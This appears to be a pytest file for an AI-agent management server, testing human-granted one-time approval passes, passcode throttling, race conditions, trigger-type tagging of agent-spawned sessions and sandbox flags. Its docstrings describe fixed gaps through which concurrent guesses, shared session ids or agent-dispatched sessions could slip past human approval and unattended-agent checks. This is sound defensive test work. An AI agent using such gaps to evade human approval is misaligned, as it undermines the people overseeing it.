    mc_state.agent_sessions['sid-n2b-3'] = {'project_id': 'proj-a', 'claude_session_id': 'csid-n2b-3',
                                            'trigger_type': 'dispatch', 'started_at': started}
    try:
        resp = _grant_pass_as_human(client, 'proj-a', 'sid-n2b-3')
        assert resp.status_code == 200
        assert resp.get_json()['status'] == 'granted'
    finally:
        mc_state.agent_sessions.pop('sid-n2b-3', None)


def test_wrong_local_auth_set_guesses_exhaust_the_attend_once_grant(client):
    """MC-994 re-review finding N3, second pass (Fenn, 2026-09-28): the
    vault-lock routes and attend-once used to burn a SEPARATE budget
    (`_VAULT_LOCK_FAILS`) from /login and /set's shared `_LOCAL_AUTH_FAILS`
    counter — a caller already shut out of /set could still run an
    unthrottled guess of the SAME passcode against attend-once instead.
    They now share the one per-IP budget: exhausting it via /set must 429
    the grant, even with the CORRECT passcode."""
    from mc import state as mc_state
    from mc.blueprints import local_auth as la
    la._LOCAL_AUTH_FAILS.clear()  # isolate from any prior test's counter
    la._local_auth_set_passcode(ATTEND_ONCE_TEST_PASSCODE)
    mc_state.agent_sessions['sid-n3-1'] = {'project_id': 'proj-a', 'claude_session_id': 'csid-n3-1',
                                           'trigger_type': 'dispatch'}
    try:
        for _ in range(la._LOCAL_AUTH_FAIL_CAP):
            r = client.post('/api/local-auth/set',
                            json={'passcode': 'stolen99', 'current': 'not-the-real-one'})
            assert r.status_code == 403
        resp = _grant_pass_as_human(client, 'proj-a', 'sid-n3-1')
        assert resp.status_code == 429
        assert resp.get_json()['error'] == 'too_many_attempts'
        assert '_attend_once_pass' not in mc_state.agent_sessions['sid-n3-1']
    finally:
        mc_state.agent_sessions.pop('sid-n3-1', None)
        la._LOCAL_AUTH_FAILS.clear()


def test_concurrent_burst_across_login_change_grant_admits_exactly_one(client):
    """MC-994 re-review finding N3, review #3 (Fenn, 2026-09-28): the shared
    per-IP counter closed the SEPARATE-budget gap above, but the
    check-then-verify-then-increment sequence itself held no lock across the
    gap between reading the fail count and incrementing it on a miss. A
    burst of concurrent wrong guesses — spread across the three routes that
    share this budget (/login, /set's current-passcode check, and the
    attend-once grant verifier, which gates through
    `secrets_routes._require_human_passcode`) — could all read the SAME
    pre-attempt count, all pass the throttle check, and all reach PBKDF2
    before any one of them recorded a failure. Measured before the fix: 9
    prior failures + 16 concurrent wrong guesses, cap 10, left the counter at
    25. `_local_auth_admit`/`_local_auth_release` make fails+in_flight the
    true worst case at every instant: exactly 1 of 16 concurrent guesses
    reaches the verifier; the other 15 are refused before ever calling it."""
    import threading
    from mc import state as mc_state
    from mc.blueprints import local_auth as la
    la._LOCAL_AUTH_FAILS.clear()
    la._LOCAL_AUTH_IN_FLIGHT.clear()
    la._local_auth_set_passcode(ATTEND_ONCE_TEST_PASSCODE)
    mc_state.agent_sessions['sid-n3-burst'] = {
        'project_id': 'proj-a', 'claude_session_id': 'csid-n3-burst',
        'trigger_type': 'dispatch',
    }
    try:
        # 9 prior failures already on the books for this (loopback) source IP.
        for _ in range(la._LOCAL_AUTH_FAIL_CAP - 1):
            r = client.post('/api/local-auth/login', json={'passcode': 'bad'})
            assert r.status_code == 403
        ip = '127.0.0.1'
        assert la._LOCAL_AUTH_FAILS[ip][0] == la._LOCAL_AUTH_FAIL_CAP - 1

        barrier = threading.Barrier(16)
        codes = []
        codes_lock = threading.Lock()

        def call(i):
            barrier.wait(timeout=5)
            kind = i % 3
            if kind == 0:
                r = client.post('/api/local-auth/login', json={'passcode': 'still-bad'})
            elif kind == 1:
                r = client.post('/api/local-auth/set',
                                json={'passcode': 'newpass', 'current': 'still-bad'})
            else:
                r = _grant_pass_as_human(client, 'proj-a', 'sid-n3-burst',
                                         passcode='still-bad')
            with codes_lock:
                codes.append(r.status_code)

        threads = [threading.Thread(target=call, args=(i,)) for i in range(16)]
        for t in threads:
            t.start()
        for t in threads:
            t.join(5)

        assert codes.count(429) == 15
        reached_verifier = [c for c in codes if c != 429]
        assert reached_verifier == [403]
        assert la._LOCAL_AUTH_FAILS[ip][0] == la._LOCAL_AUTH_FAIL_CAP
        assert ip not in la._LOCAL_AUTH_IN_FLIGHT
        assert '_attend_once_pass' not in mc_state.agent_sessions['sid-n3-burst']
    finally:
        mc_state.agent_sessions.pop('sid-n3-burst', None)
        la._LOCAL_AUTH_FAILS.clear()
        la._LOCAL_AUTH_IN_FLIGHT.clear()


def test_success_after_admit_still_resets_shared_counter(client):
    """Plus the success path: a correct passcode through the SAME
    admit/release pair still clears the counter, same as before the race
    fix."""
    from mc.blueprints import local_auth as la
    la._LOCAL_AUTH_FAILS.clear()
    la._local_auth_set_passcode(ATTEND_ONCE_TEST_PASSCODE)
    ip = '127.0.0.1'
    r = client.post('/api/local-auth/login', json={'passcode': 'bad'})
    assert r.status_code == 403
    assert la._LOCAL_AUTH_FAILS[ip][0] == 1
    r = client.post('/api/local-auth/login', json={'passcode': ATTEND_ONCE_TEST_PASSCODE})
    assert r.status_code == 200
    assert ip not in la._LOCAL_AUTH_FAILS
    la._LOCAL_AUTH_FAILS.clear()


def test_consume_with_no_pass_granted_reports_not_consumed(client):
    """The steward fence's own posture depends on this: no open pass means
    the blocked action stays blocked."""
    from mc import state as mc_state
    mc_state.agent_sessions['sid-k'] = {'project_id': 'proj-a', 'claude_session_id': 'csid-k',
                                        'trigger_type': 'dispatch'}
    try:
        resp = _consume_pass(client, 'csid-k')
        assert resp.status_code == 200
        assert resp.get_json()['consumed'] is False
    finally:
        mc_state.agent_sessions.pop('sid-k', None)


def test_consume_unknown_session_404s(client):
    resp = _consume_pass(client, 'csid-nobody')
    assert resp.status_code == 404
    assert resp.get_json()['consumed'] is False


def test_consume_refuses_ambiguous_claude_session_id(client):
    """Fenn finding 5: two MC chats sharing a Claude conversation id used to
    let B's hook spend a pass a human granted to A. Consume must refuse
    outright rather than guess which record the human meant, even when only
    one of the two actually holds an open pass."""
    from mc import state as mc_state
    mc_state.agent_sessions['sid-amb-a'] = {'project_id': 'proj-a', 'claude_session_id': 'csid-amb',
                                            'trigger_type': 'dispatch'}
    mc_state.agent_sessions['sid-amb-b'] = {'project_id': 'proj-a', 'claude_session_id': 'csid-amb',
                                            'trigger_type': 'dispatch'}
    try:
        granted = _grant_pass_as_human(client, 'proj-a', 'sid-amb-a')
        assert granted.get_json()['status'] == 'granted'
        resp = _consume_pass(client, 'csid-amb')
        assert resp.status_code == 409
        assert resp.get_json()['consumed'] is False
        # Refused, not spent — A's pass must still be sitting there afterward.
        assert '_attend_once_pass' in mc_state.agent_sessions['sid-amb-a']
    finally:
        mc_state.agent_sessions.pop('sid-amb-a', None)
        mc_state.agent_sessions.pop('sid-amb-b', None)


def test_consume_reverifies_ambiguity_after_acquiring_the_lock(client):
    """MC-994 re-review finding N5 (Fenn, 2026-09-28): the first cut's
    ambiguity check ran only on the pre-lock snapshot, before the project's
    manager lock was even known — a session B sharing A's claude_session_id,
    inserted into the SAME project between that snapshot and
    `get_manager(project_id).lock`, was invisible to it, so consume still
    spent A's pass while B (now ambiguous) sat there too. Reproduces the
    exact interleaving Fenn's probe used: B is inserted at the moment
    consume asks for the project's manager, i.e. exactly the gap between the
    unlocked snapshot and the lock acquisition."""
    from unittest import mock
    from mc import state as mc_state
    from mc.blueprints import agent_routes as ar
    mc_state.agent_sessions['sid-race-a'] = {'project_id': 'proj-a', 'claude_session_id': 'csid-race',
                                              'trigger_type': 'dispatch'}
    try:
        granted = _grant_pass_as_human(client, 'proj-a', 'sid-race-a')
        assert granted.get_json()['status'] == 'granted'

        real_get_manager = ar.get_manager
        injected = {'done': False}

        def _get_manager_and_inject(project_id):
            if not injected['done']:
                injected['done'] = True
                mc_state.agent_sessions['sid-race-b'] = {
                    'project_id': 'proj-a', 'claude_session_id': 'csid-race',
                    'trigger_type': 'dispatch'}
            return real_get_manager(project_id)

        with mock.patch.object(ar, 'get_manager', side_effect=_get_manager_and_inject):
            resp = _consume_pass(client, 'csid-race')
        assert resp.status_code == 409
        assert resp.get_json()['consumed'] is False
        # Refused, not spent — A's pass must still be sitting there afterward.
        assert '_attend_once_pass' in mc_state.agent_sessions['sid-race-a']
    finally:
        mc_state.agent_sessions.pop('sid-race-a', None)
        mc_state.agent_sessions.pop('sid-race-b', None)


def test_consume_refuses_pass_bound_to_a_different_session_record(client):
    """Belt-and-braces on top of the ambiguity refusal: a pass records the MC
    session_id it was granted to at grant time; if the record consume would
    spend from doesn't match, refuse rather than trust the claude_session_id
    lookup alone."""
    from mc import state as mc_state
    mc_state.agent_sessions['sid-bind'] = {
        'project_id': 'proj-a', 'claude_session_id': 'csid-bind', 'trigger_type': 'dispatch',
        '_attend_once_pass': {'expires_at': '2099-01-01T00:00:00+00:00', 'mc_session_id': 'sid-someone-else'},
    }
    try:
        resp = _consume_pass(client, 'csid-bind')
        assert resp.status_code == 409
        assert resp.get_json()['consumed'] is False
        assert '_attend_once_pass' in mc_state.agent_sessions['sid-bind']
    finally:
        mc_state.agent_sessions.pop('sid-bind', None)


def test_consume_expired_pass_refused(client):
    """A pass past its expires_at must be treated as absent, not spendable —
    pins the 10-minute TTL without sleeping in the test."""
    from datetime import datetime, timedelta, timezone
    from mc import state as mc_state
    mc_state.agent_sessions['sid-l'] = {
        'project_id': 'proj-a', 'claude_session_id': 'csid-l', 'trigger_type': 'dispatch',
        '_attend_once_pass': {'expires_at': (datetime.now(timezone.utc)
                                             - timedelta(seconds=1)).isoformat()},
    }
    try:
        resp = _consume_pass(client, 'csid-l')
        assert resp.get_json()['consumed'] is False
        assert '_attend_once_pass' not in mc_state.agent_sessions['sid-l']
    finally:
        mc_state.agent_sessions.pop('sid-l', None)


def test_consume_spends_an_open_pass_exactly_once_under_concurrency(client):
    """Two PreToolUse hook calls racing to spend the same pass must not both
    succeed — the grant+pop happens under the project manager lock, so
    exactly one of two concurrent consume calls gets consumed:true."""
    import threading
    from mc import state as mc_state
    mc_state.agent_sessions['sid-m'] = {'project_id': 'proj-a', 'claude_session_id': 'csid-m',
                                        'trigger_type': 'dispatch'}
    try:
        granted = _grant_pass_as_human(client, 'proj-a', 'sid-m')
        assert granted.get_json()['status'] == 'granted'

        results = [False, False]

        def _consume(i):
            results[i] = _consume_pass(client, 'csid-m').get_json()['consumed']

        threads = [threading.Thread(target=_consume, args=(i,)) for i in range(2)]
        for t in threads:
            t.start()
        for t in threads:
            t.join()

        assert sorted(results) == [False, True]
        assert '_attend_once_pass' not in mc_state.agent_sessions['sid-m']
        # A pass, once spent, cannot be spent again by a later, non-racing call.
        assert _consume_pass(client, 'csid-m').get_json()['consumed'] is False
    finally:
        mc_state.agent_sessions.pop('sid-m', None)


def test_agent_status_surfaces_open_attend_once_pass(client):
    """The chat header pill refreshes from server truth (not a local timer),
    so /agent/status must carry the pass state the grant route wrote."""
    from mc import state as mc_state
    mc_state.agent_sessions['sid-n'] = {
        'project_id': 'proj-a', 'session_id': 'sid-n', 'claude_session_id': 'csid-n',
        'trigger_type': 'dispatch', 'status': 'idle', 'task': '', 'log_lines': [],
        'started_at': '', 'usage': {}, 'cost_usd': 0, 'num_turns': 0,
    }
    try:
        assert _grant_pass_as_human(client, 'proj-a', 'sid-n').get_json()['status'] == 'granted'
        resp = client.get('/api/project/proj-a/agent/status')
        row = next(s for s in resp.get_json()['sessions'] if s['session_id'] == 'sid-n')
        assert row['attend_once_pass']['open'] is True
    finally:
        mc_state.agent_sessions.pop('sid-n', None)


# ── POST /api/project/<id>/agent/dispatch stamps trigger_type='dispatch' ────
# for an agent-sourced call (2026-09-14, UNATTENDED_AGENT_PERMISSIONS_AUDIT).
# Before this fix the route always left trigger_type at its 'manual' default,
# so a session another agent spawned unattended via this exact endpoint was
# indistinguishable from a human clicking "+New chat" — invisible to
# is_unattended_caller, the secrets vault's detect_unattended_context, and
# steward/fence.py's generalized arming, all of which trust trigger_type.

def test_dispatch_route_stamps_dispatch_trigger_type_for_agent_source(client, monkeypatch):
    from mc.blueprints import agent_routes as ar
    captured = {}
    monkeypatch.setattr(ar, '_dispatch_agent_internal',
                        lambda *a, **kw: captured.update(kw) or 'sid-x')
    # No Origin header, no 'client' field → the existing source='agent'
    # heuristic (a raw agent/curl dispatch, not the browser UI).
    resp = client.post('/api/project/p1/agent/dispatch', json={'task': 'do a thing'})
    assert resp.status_code == 200
    assert captured.get('source') == 'agent'
    assert captured.get('trigger_type') == 'dispatch'


def test_dispatch_route_keeps_manual_trigger_type_for_ui_source(client, monkeypatch):
    from mc.blueprints import agent_routes as ar
    captured = {}
    monkeypatch.setattr(ar, '_dispatch_agent_internal',
                        lambda *a, **kw: captured.update(kw) or 'sid-x')
    resp = client.post('/api/project/p1/agent/dispatch', json={'task': 'do a thing'},
                       headers={'Origin': 'http://localhost:5199'})
    assert resp.status_code == 200
    assert captured.get('source') != 'agent'
    assert captured.get('trigger_type') == 'manual'


def test_dispatch_route_keeps_manual_trigger_type_for_explicit_ui_client(client, monkeypatch):
    from mc.blueprints import agent_routes as ar
    captured = {}
    monkeypatch.setattr(ar, '_dispatch_agent_internal',
                        lambda *a, **kw: captured.update(kw) or 'sid-x')
    # Backlog 40260b57: with no Origin and no attributable peer, a dispatch fails
    # closed to 'dispatch' whenever a managed session process exists. Pin the
    # unattributed precondition (tracked_processes leaks between tests) so this
    # still tests the hinted-source path, not the attribution fallback.
    monkeypatch.setattr(ar._caller_attribution, 'managed_roots', lambda *a: {})
    resp = client.post('/api/project/p1/agent/dispatch',
                       json={'task': 'do a thing', 'source': 'ui'})
    assert resp.status_code == 200
    assert captured.get('trigger_type') == 'manual'


# ── _dispatch_via_runtime -> CodexRuntime.dispatch sandbox wiring ─────────────
# (UNATTENDED_AGENT_PERMISSIONS_AUDIT §4 risk #1). agent_runtime.py never
# reads server CONFIG directly (testability — see ClaudeRuntime.build_command's
# docstring), so `_dispatch_via_runtime` must compute the flag from
# mc.state.CONFIG and hand it across the seam as a plain bool on every codex
# dispatch. A stub runtime stands in for CodexRuntime so this doesn't need a
# real `codex` binary — only the wiring is under test here (the decision
# logic itself is covered by tests/test_codex_unattended_sandbox.py).

class _StubCodexRuntime:
    name = 'codex'

    def model_supported(self, model):
        return False

    def latest_for(self, tier):
        """Stand-in for AgentRuntime.latest_for: these tests exercise
        dispatch-flag plumbing, not model-hierarchy tier tracking, so an
        empty tier head (native default) keeps them independent of it."""
        return ''

    def __init__(self):
        self.dispatch_kwargs = None

    def build_command(self, **kwargs):
        return ['codex', 'exec']

    def dispatch(self, **kwargs):
        self.dispatch_kwargs = kwargs
        from mc import agent_runtime as art
        return art.SessionHandle(
            mc_session_id=kwargs.get('mc_session_id') or 'sid-stub',
            provider='codex', mode='A',
            project_path=kwargs.get('project_path', ''),
            project_id=kwargs.get('project_id', ''),
            session_dict=kwargs.get('session_dict') or {},
            started_at='2026-09-14T00:00:00Z',
            capabilities=None, meta={},
        )


def _dispatch_via_runtime_with_stub(monkeypatch, *, trigger_type):
    from mc.blueprints import agent_routes as ar
    stub = _StubCodexRuntime()
    monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: stub)
    monkeypatch.setattr(ar, '_recent_claude_transcripts', lambda *a, **k: [])
    ar._dispatch_via_runtime(
        {'id': 'proj-stub', 'project_path': str(Path(__file__).parent)},
        'do a thing', provider_name='codex', trigger_type=trigger_type)
    return stub


def test_dispatch_via_runtime_passes_config_flag_true_to_codex(monkeypatch, client):
    from mc import state as mc_state
    monkeypatch.setitem(mc_state.CONFIG, 'codex_unattended_sandbox', True)
    stub = _dispatch_via_runtime_with_stub(monkeypatch, trigger_type='schedule')
    assert stub.dispatch_kwargs['unattended_sandbox_enabled'] is True


def test_dispatch_via_runtime_passes_config_flag_false_to_codex(monkeypatch, client):
    from mc import state as mc_state
    monkeypatch.setitem(mc_state.CONFIG, 'codex_unattended_sandbox', False)
    stub = _dispatch_via_runtime_with_stub(monkeypatch, trigger_type='schedule')
    assert stub.dispatch_kwargs['unattended_sandbox_enabled'] is False


def test_dispatch_via_runtime_defaults_flag_true_when_unset(monkeypatch, client):
    from mc import state as mc_state
    monkeypatch.delitem(mc_state.CONFIG, 'codex_unattended_sandbox', raising=False)
    stub = _dispatch_via_runtime_with_stub(monkeypatch, trigger_type='workflow')
    # Config key absent entirely (fresh install pre-migration) still resolves
    # to the documented default (True) via state.CONFIG.get(..., True).
    assert stub.dispatch_kwargs['unattended_sandbox_enabled'] is True


def test_dispatch_via_runtime_carries_trigger_type_onto_session_dict(monkeypatch, client):
    stub = _dispatch_via_runtime_with_stub(monkeypatch, trigger_type='hivemind_worker')
    assert stub.dispatch_kwargs['session_dict']['trigger_type'] == 'hivemind_worker'


def test_providers_in_use_codex_only_install_drops_claude_fallback(client, monkeypatch):
    """The Keegan case: default_provider unset, claude CLI not installed. The
    'claude' fallback is not a choice anyone made, so claude must not be
    in_use, or the Claude sign-in banner nags a Codex-only user forever (the
    picker never offers itself when only one CLI is installed)."""
    from mc.blueprints import agent_routes as ar
    from mc import state
    import mc.characters as _chars
    monkeypatch.setattr(ar, 'load_projects', lambda: [])
    monkeypatch.setattr(_chars, 'list_characters', lambda **kw: [])
    monkeypatch.setattr(ar._agent_runtime, 'claude_installed', lambda: False)
    monkeypatch.setitem(state.CONFIG, 'default_provider', '')
    assert 'claude' not in ar._providers_in_use()
    # An explicit choice always counts, installed or not.
    monkeypatch.setitem(state.CONFIG, 'default_provider', 'codex')
    assert ar._providers_in_use() == {'codex'}


# ── Missing-CLI dispatch fails fast, once, with the install message ──────────
# Fresh-install report 2026-09-15: a Codex dispatch with no `codex` binary on
# PATH surfaced a generic 500 ("dispatch failed: codex CLI not installed...")
# instead of the single-source-of-truth _cli_missing_message() every other
# missing-CLI path already used (FileNotFoundError from a raw Popen). Root
# cause: every non-claude runtime's dispatch() pre-flight check raised a bare
# RuntimeError, which is NOT the FileNotFoundError agent_dispatch()'s except
# clause special-cased — so it fell into the generic branch, and the session
# never got marked non-retryable, leaving a follow-up on the same session free
# to have Guardian burn through GUARDIAN_MAX_RECOVERIES retrying a failure no
# retry can fix. CLINotInstalledError (mc/agent_runtime.py) closes both gaps:
# a dedicated, catchable class, always routed through _cli_missing_message(),
# and always trips the session's circuit breaker on the first failure.

class _StubMissingCLIRuntime:
    """Stands in for CodexRuntime/GeminiRuntime/etc. when their real binary
    isn't installed — dispatch() raises exactly what those runtimes raise."""
    name = 'codex'
    display_name = 'Codex'

    def model_supported(self, model):
        return False

    def latest_for(self, tier):
        """See _StubCodexRuntime.latest_for — same reasoning."""
        return ''

    def build_command(self, **kwargs):
        return ['codex', 'exec']

    def dispatch(self, **kwargs):
        from mc import agent_runtime as art
        raise art.CLINotInstalledError(
            "codex CLI not installed — run: npm install -g @openai/codex")

    def health_check(self):
        from mc import agent_runtime as art
        return art.HealthStatus(
            installed=False, binary_path=None, version=None,
            auth_state=art.AuthState(status='unknown', last_checked=''),
            install_hint='npm install -g @openai/codex')


def test_dispatch_via_runtime_missing_cli_trips_circuit_breaker_once(monkeypatch, client):
    """No retry loop: the session created for the failed dispatch is marked
    non-retryable on the FIRST attempt — recovery_attempts stays at its
    initial 0, and _guardian_should_recover refuses ever to fire for it."""
    from mc import state as mc_state
    from mc.blueprints import agent_routes as ar
    stub = _StubMissingCLIRuntime()
    monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: stub)
    monkeypatch.setattr(ar, '_recent_claude_transcripts', lambda *a, **k: [])
    try:
        with pytest.raises(Exception):
            ar._dispatch_via_runtime(
                {'id': 'proj-missing-cli', 'project_path': str(Path(__file__).parent)},
                'do a thing', provider_name='codex', trigger_type='manual')
        sessions = [s for s in mc_state.agent_sessions.values()
                    if s.get('project_id') == 'proj-missing-cli']
        assert len(sessions) == 1
        session = sessions[0]
        assert session['status'] == 'error'
        assert session['circuit_breaker_tripped'] is True
        assert session['pending_recovery_message'] is None
        assert session.get('recovery_attempts', 0) == 0  # never even tried once
        assert ar._guardian_should_recover(session) is False
        assert any('npm install -g @openai/codex' in line
                  for line in session['log_lines'])
    finally:
        mc_state.agent_sessions.clear()


def test_dispatch_route_missing_cli_returns_install_message_not_generic(client, monkeypatch):
    """The route-level response must be the SAME _cli_missing_message() text
    Settings and the FileNotFoundError path already use — not the generic
    'dispatch failed: <raw exception>' branch a bare RuntimeError used to
    fall into."""
    from mc.blueprints import agent_routes as ar
    stub = _StubMissingCLIRuntime()
    monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: stub)
    monkeypatch.setattr(ar, '_recent_claude_transcripts', lambda *a, **k: [])
    monkeypatch.setattr(ar, 'load_project', lambda pid: {
        'id': 'proj-missing-cli-2', 'project_path': str(Path(__file__).parent)})
    resp = client.post('/api/project/proj-missing-cli-2/agent/dispatch',
                       json={'task': 'do a thing', 'provider': 'codex',
                             'source': 'ui'})
    assert resp.status_code == 500
    body = resp.get_json()
    assert not body['error'].startswith('dispatch failed:')
    assert 'Install it with: npm install -g @openai/codex' in body['error']
    from mc import state as mc_state
    mc_state.agent_sessions.clear()


# ── F6: PowerShell ExecutionPolicy during vendor install ─────────────────────

def _scopes(**kw):
    base = {'MachinePolicy': 'Undefined', 'UserPolicy': 'Undefined', 'Process': 'Undefined',
            'CurrentUser': 'Undefined', 'LocalMachine': 'Undefined'}
    base.update(kw)
    return base


@pytest.mark.parametrize('scopes,action,effective', [
    # Clean Windows client: nothing defined anywhere -> Undefined -> fix it.
    (_scopes(), 'set', 'Undefined'),
    (_scopes(LocalMachine='Restricted'), 'set', 'Restricted'),
    (_scopes(CurrentUser='Restricted'), 'set', 'Restricted'),
    # CurrentUser outranks LocalMachine: a user-level RemoteSigned stands even
    # over a Restricted machine default, and vice versa for a user AllSigned.
    (_scopes(CurrentUser='RemoteSigned', LocalMachine='Restricted'), 'unchanged', 'RemoteSigned'),
    (_scopes(CurrentUser='AllSigned', LocalMachine='RemoteSigned'), 'left_alone', 'AllSigned'),
    (_scopes(LocalMachine='AllSigned'), 'left_alone', 'AllSigned'),
    (_scopes(LocalMachine='RemoteSigned'), 'unchanged', 'RemoteSigned'),
    (_scopes(CurrentUser='Bypass'), 'unchanged', 'Bypass'),
    (_scopes(LocalMachine='Unrestricted'), 'unchanged', 'Unrestricted'),
    # Group Policy always wins and is never overridden, blocking or not.
    (_scopes(MachinePolicy='AllSigned'), 'left_alone', 'AllSigned'),
    (_scopes(MachinePolicy='Restricted', CurrentUser='Undefined'), 'left_alone', 'Restricted'),
    (_scopes(UserPolicy='AllSigned'), 'left_alone', 'AllSigned'),
    (_scopes(MachinePolicy='RemoteSigned', CurrentUser='Restricted'), 'unchanged', 'RemoteSigned'),
    # A Process-scope value is per-shell and must not steer a persistent write.
    (_scopes(Process='Bypass'), 'set', 'Undefined'),
    (_scopes(Process='AllSigned'), 'set', 'Undefined'),
    # Case/whitespace from the shell must not defeat the check.
    (_scopes(CurrentUser=' restricted '), 'set', 'restricted'),
])
def test_execution_policy_decision(scopes, action, effective):
    from mc.blueprints import agent_routes as ar
    assert ar._execution_policy_decision(scopes) == (action, effective)


def test_execution_policy_set_reports_and_writes_once(monkeypatch):
    from mc.blueprints import agent_routes as ar
    writes = []
    monkeypatch.setattr(ar.sys, 'platform', 'win32')
    monkeypatch.setattr(ar, '_read_powershell_execution_scopes',
                        lambda: _scopes(LocalMachine='Restricted'))
    monkeypatch.setattr(ar, '_set_powershell_execution_policy_remotesigned',
                        lambda: writes.append(1))
    out = ar._ensure_powershell_execution_policy()
    assert writes == [1]
    assert out['action'] == 'set' and out['effective'] == 'Restricted'
    assert 'RemoteSigned' in out['message'] and 'Restricted' in out['message']
    assert 'Undo with' in out['message']


@pytest.mark.parametrize('scopes,action', [
    (_scopes(LocalMachine='AllSigned'), 'left_alone'),
    (_scopes(MachinePolicy='AllSigned'), 'left_alone'),
    (_scopes(LocalMachine='RemoteSigned'), 'unchanged'),
])
def test_execution_policy_never_writes_when_not_needed(monkeypatch, scopes, action):
    from mc.blueprints import agent_routes as ar
    monkeypatch.setattr(ar.sys, 'platform', 'win32')
    monkeypatch.setattr(ar, '_read_powershell_execution_scopes', lambda: scopes)
    monkeypatch.setattr(ar, '_set_powershell_execution_policy_remotesigned',
                        lambda: pytest.fail('must not write'))
    out = ar._ensure_powershell_execution_policy()
    assert out['action'] == action
    # Only a deliberate, blocking policy earns a UI message; an already-fine
    # one stays silent.
    assert bool(out['message']) == (action == 'left_alone')


def test_execution_policy_write_failure_is_reported_not_raised(monkeypatch):
    from mc.blueprints import agent_routes as ar
    monkeypatch.setattr(ar.sys, 'platform', 'win32')
    monkeypatch.setattr(ar, '_read_powershell_execution_scopes', lambda: _scopes())
    monkeypatch.setattr(ar, '_set_powershell_execution_policy_remotesigned',
                        lambda: 'access denied')
    out = ar._ensure_powershell_execution_policy()
    assert out['action'] == 'failed'
    assert 'access denied' in out['message']


def test_execution_policy_unreadable_and_non_windows_do_nothing(monkeypatch):
    from mc.blueprints import agent_routes as ar
    monkeypatch.setattr(ar, '_read_powershell_execution_scopes',
                        lambda: pytest.fail('non-windows must not probe'))
    monkeypatch.setattr(ar.sys, 'platform', 'linux')
    assert ar._ensure_powershell_execution_policy()['action'] == 'not_applicable'
    monkeypatch.setattr(ar.sys, 'platform', 'win32')
    monkeypatch.setattr(ar, '_read_powershell_execution_scopes', lambda: None)
    monkeypatch.setattr(ar, '_set_powershell_execution_policy_remotesigned',
                        lambda: pytest.fail('unreadable policy must not be written'))
    assert ar._ensure_powershell_execution_policy() == {
        'action': 'unknown', 'effective': None, 'message': ''}


def test_install_launch_routes_surface_execution_policy(monkeypatch, client):
    """Both install routes must set the policy AFTER the terminal launched and
    return the message the UI shows; a failed launch must not touch it."""
    from mc.blueprints import agent_routes as ar
    runtimes = {'gemini': _BatchInstallRuntime('npm install -g @google/gemini-cli')}
    order = []
    monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: runtimes[name])
    monkeypatch.setattr(ar.shutil, 'which', lambda name: '/x/' + name)
    monkeypatch.setattr(ar, '_launch_install_terminal',
                        lambda c: (order.append('launch') or 'sess-1', None))
    monkeypatch.setattr(ar, '_ensure_powershell_execution_policy',
                        lambda: order.append('policy') or {
                            'action': 'set', 'effective': 'Restricted', 'message': 'MSG'})
    single = client.post('/api/agent/provider/gemini/install-launch').get_json()
    batch = client.post('/api/agent/providers/install-launch',
                        json={'names': ['gemini']}).get_json()
    assert order == ['launch', 'policy', 'launch', 'policy']
    assert single['execution_policy']['message'] == 'MSG'
    assert batch['execution_policy']['message'] == 'MSG'
    assert single['session_id'] == 'sess-1'
    assert batch['session_id'] == 'sess-1'

    order.clear()
    monkeypatch.setattr(ar, '_launch_install_terminal', lambda c: (None, 'no terminal'))
    failed = client.post('/api/agent/provider/gemini/install-launch').get_json()
    assert failed['ok'] is False and 'policy' not in order


class _FakeInstallProc:
    """Minimal Popen stand-in for launch_pipe_session, real pipe so the
    verbatim _read_terminal_stream reader thread runs end-to-end (same trick
    test_terminal_routes.py's FakeProc uses). Closed immediately so the
    reader observes EOF right away and the test doesn't hang on a real
    child."""
    _next_pid = 993000

    def __init__(self):
        r, w = os.pipe()
        self.stdout = os.fdopen(r, 'rb')
        self.stdin = io.BytesIO()
        os.close(w)  # immediate EOF
        _FakeInstallProc._next_pid += 1
        self.pid = _FakeInstallProc._next_pid

    def wait(self, timeout=None):
        return 0

    def poll(self):
        return 0

    def kill(self):
        pass


def test_install_launch_opens_a_real_terminal_session(monkeypatch, client):
    """F-install (clean-VM run 2026-09-22): the original bug was FALSE
    SUCCESS — `start cmd` returning as soon as the shell spawned, and no
    window ever appearing (wrong Windows session / over the tunnel), while
    the route still answered ok:true. This does NOT mock
    `_launch_install_terminal` — it exercises the real
    launch_pipe_session -> terminal_routes plumbing (only subprocess.Popen is
    faked, same seam test_terminal_routes.py uses) and asserts a genuine
    entry lands in mc.state.terminal_sessions, keyed by the session_id the
    response hands back — the thing openTerminalPopout(session_id) actually
    attaches to, not just a truthy flag.
    """
    from mc import state as mc_state
    from mc.blueprints import agent_routes as ar
    from mc.blueprints import terminal_routes as tr

    before_terms = dict(mc_state.terminal_sessions)
    before_procs = dict(mc_state.tracked_processes)
    mc_state.terminal_sessions.clear()
    mc_state.tracked_processes.clear()
    try:
        runtimes = {'codex': _BatchInstallRuntime('npm install -g @openai/codex')}
        monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: runtimes[name])
        monkeypatch.setattr(ar.shutil, 'which', lambda name: '/x/' + name)  # npm present
        monkeypatch.setattr(ar, '_npm_major_version', lambda npm_bin: 12)
        monkeypatch.setattr(tr, 'subprocess', types.SimpleNamespace(
            Popen=lambda *a, **kw: _FakeInstallProc(), PIPE=-1, STDOUT=-2))

        response = client.post('/api/agent/providers/install-launch',
                               json={'names': ['codex']})
        assert response.status_code == 200
        body = response.get_json()
        assert body['ok'] is True
        sid = body['session_id']
        assert sid and len(sid) == 12
        assert body['pty'] is False
        assert sid in mc_state.terminal_sessions
        session = mc_state.terminal_sessions[sid]
        # MC-959: the vendor segment is wrapped with its own pass/fail marker.
        assert session['command'] == body['command']
        assert '(npm install -g --allow-scripts=@openai/codex @openai/codex)' in session['command']
        assert '[clayrune-install] codex ok' in session['command']
        assert bool(session.get('is_pty')) is False
    finally:
        mc_state.terminal_sessions.clear()
        mc_state.terminal_sessions.update(before_terms)
        mc_state.tracked_processes.clear()
        mc_state.tracked_processes.update(before_procs)


def test_install_launch_failure_returns_ok_false_with_command(monkeypatch, client):
    """Requirement: a launch that genuinely could not start must return
    ok:false with a usable `command` for the user to run by hand — never
    report success for a window nobody can see. Exercises the real
    launch_pipe_session failure path (Popen raising), not a mocked seam."""
    from mc.blueprints import agent_routes as ar
    from mc.blueprints import terminal_routes as tr

    def _boom(*a, **kw):
        raise OSError('no such file or directory')
